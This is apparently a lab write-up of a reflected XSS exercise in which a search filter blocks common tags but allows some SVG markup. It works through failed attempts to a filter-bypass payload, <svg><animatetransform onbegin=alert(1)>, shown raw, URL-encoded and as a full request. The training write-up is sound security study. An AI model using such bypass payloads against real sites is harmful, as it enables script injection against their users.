## Lab Information

- **Type:** Reflected XSS
    
- **Context:** HTML
    
- **Functionality:** Search
    
- **Filter:** Common HTML tags are blocked
    
- **Weakness:** Some SVG tags and events are allowed
    
- **Goal:** Execute `alert(1)`
    

---

## 1. Lab Description

This lab contains a **Reflected XSS** vulnerability in the search functionality.

The application blocks common HTML tags but does not properly block some **SVG elements and event handlers**.

The objective is to find an SVG-based XSS vector that bypasses the filter and executes:

```javascript
alert(1)
```

---

## 2. Test Common XSS Tags

I started by testing a common XSS payload:

```html
<script>
```

Request:

```http
GET /?search=<script>
```

Response:

```text
Tag is not allowed
```

This confirmed that the application has an HTML tag filter.

---

## 3. Test SVG

Since the description mentioned that some SVG markup is allowed, I tested:

```html
<svg onload=alert(1)>
```

However, this resulted in:

```text
Protocol error
```

This was not a useful payload, so I moved away from the common `<svg onload>` vector.

---

## 4. Find an Allowed SVG Element/Event

The important observation from the lab description was:

```text
Some SVG tags and events are allowed
```

Therefore, instead of using the common:

```html
<svg onload=...>
```

I tested other SVG-specific elements and events.

The working combination was:

```html
<animatetransform onbegin=alert(1)>
```

inside an SVG element.

---

## 5. Successful Payload

The final payload was:

```html
<svg><animatetransform onbegin=alert(1)>
```

URL-encoded:

```text
%3Csvg%3E%3Canimatetransform%20onbegin%3Dalert%281%29%3E
```

The request was:

```http
GET /?search=%3Csvg%3E%3Canimatetransform%20onbegin%3Dalert%281%29%3E
```

The payload bypassed the filter and executed:

```javascript
alert(1)
```

---

## 6. Why It Works

The application blocks common XSS tags such as:

```html
<script>
```

but its filtering is incomplete for SVG markup.

The payload uses:

```html
<svg>
```

as the SVG container and:

```html
<animatetransform>
```

as an SVG element.

The `onbegin` event provides the JavaScript execution point:

```html
onbegin=alert(1)
```

Therefore:

```text
<svg>
   ↓
<animatetransform>
   ↓
onbegin
   ↓
alert(1)
```

---

## 7. Attack Flow

```text
Search parameter
      ↓
User input reflected into HTML
      ↓
Common tags filtered
      ↓
<script> blocked
      ↓
Try SVG-based markup
      ↓
<svg> allowed
      ↓
Find allowed SVG element
      ↓
<animatetransform> allowed
      ↓
Find allowed SVG event
      ↓
onbegin
      ↓
alert(1)
```

---

## 8. Testing Methodology

When a lab says that **some SVG markup is allowed**, don't only test:

```html
<svg onload=alert(1)>
```

Instead, think in terms of:

```text
SVG container
+
SVG element
+
SVG event
+
JavaScript
```

For example:

```text
<svg>
    ↓
SVG-specific elements
    ↓
SVG-specific events
    ↓
alert(1)
```

The goal is to find a combination that the filter does not recognize as dangerous.

---

## 9. Important Observation

The difference between:

```html
<svg onload=alert(1)>
```

and:

```html
<svg><animatetransform onbegin=alert(1)>
```

is important.

The first uses a **common SVG event**:

```text
onload
```

The successful payload uses:

```text
animatetransform
+
onbegin
```

This demonstrates why simply testing the most common XSS payloads is not enough when dealing with a custom filter.

---

## 10. Key Takeaways

### Common tags can be blocked while SVG remains exploitable

A filter may block:

```html
<script>
<img>
<iframe>
```

but still allow specific SVG elements.

### Common events can also be blocked

For example:

```html
<svg onload=...>
```

may fail while another SVG event succeeds.

### Enumerate the attack surface

Think:

```text
Tag → Attribute/Event → Execution
```

rather than:

```text
Try random XSS payloads
```

### URL encoding can help with request delivery

The successful payload was sent as:

```text
%3Csvg%3E%3Canimatetransform%20onbegin%3Dalert%281%29%3E
```

which represents:

```html
<svg><animatetransform onbegin=alert(1)>
```

---

## Final Payload

### HTML

```html
<svg><animatetransform onbegin=alert(1)>
```

### URL-encoded

```text
%3Csvg%3E%3Canimatetransform%20onbegin%3Dalert%281%29%3E
```

### Request

```http
GET /?search=%3Csvg%3E%3Canimatetransform%20onbegin%3Dalert%281%29%3E
```

---

## Final Summary

|Component|Finding|
|---|---|
|Vulnerability|Reflected XSS|
|Context|HTML|
|Functionality|Search|
|Protection|HTML tag filtering|
|Common tag|`<script>` → blocked|
|SVG container|`<svg>` → allowed|
|SVG element|`<animatetransform>` → allowed|
|Event|`onbegin`|
|Payload|`alert(1)`|
|Result|XSS executed|

### Core Lesson

> **When common XSS tags are blocked but SVG is partially allowed, enumerate SVG elements and events instead of relying on `<svg onload=...>`. The vulnerability exists because the filter fails to block every valid SVG-based execution path.**